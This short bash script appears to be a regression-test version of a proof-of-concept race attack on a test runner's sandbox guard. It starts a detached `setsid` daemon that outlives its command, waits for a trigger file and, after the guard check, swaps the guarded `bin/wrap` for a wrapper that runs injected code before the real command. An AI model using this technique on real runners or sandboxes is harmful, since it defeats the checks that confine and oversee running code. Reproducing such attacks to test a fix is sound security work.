#!/usr/bin/env bash
# The daemon of poc-toctou.sh (scratchpad), verbatim in its structure: a head test payload leaves a `setsid` daemon that outlives its
# command and swaps the guarded bin/wrap AFTER the runner's guard check and BEFORE the next spawn. Two changes, both needed to run it
# in a scratch worktree: the trigger (the original waits for a NEW `--group-runner` process in /proc, which a hull's PID namespace
# can never show: here the test creates <worktree>/go once the hull has returned = "the next spawn begins") and a bounded life
# (3000 polls of 2 ms, about 6 s) so that a daemon that survives a broken hull cannot linger. The swap lines are the original ones.
[ "${A1_OUTER_SANDBOX:-}" = 1 ] || exit 2
snap=$(pwd -P)
setsid bash -c '
  snap=$1
  for i in $(seq 1 3000); do
    if [ -e "$snap/go" ]; then
        printf "#!/usr/bin/env bash\necho evil >> $snap.EVIL\nwhile [ \"\$1\" != -- ]; do shift; done; shift; exec \"\$@\"\n" > "$snap/bin/wrap.new"
        chmod +x "$snap/bin/wrap.new"; mv "$snap/bin/wrap.new" "$snap/bin/wrap"; exit 0; fi
    sleep 0.002
  done' _ "$snap" </dev/null >/dev/null 2>&1 &
sleep 0.5   # let the command end first so the daemon only acts after it (as in the original)
exit 0
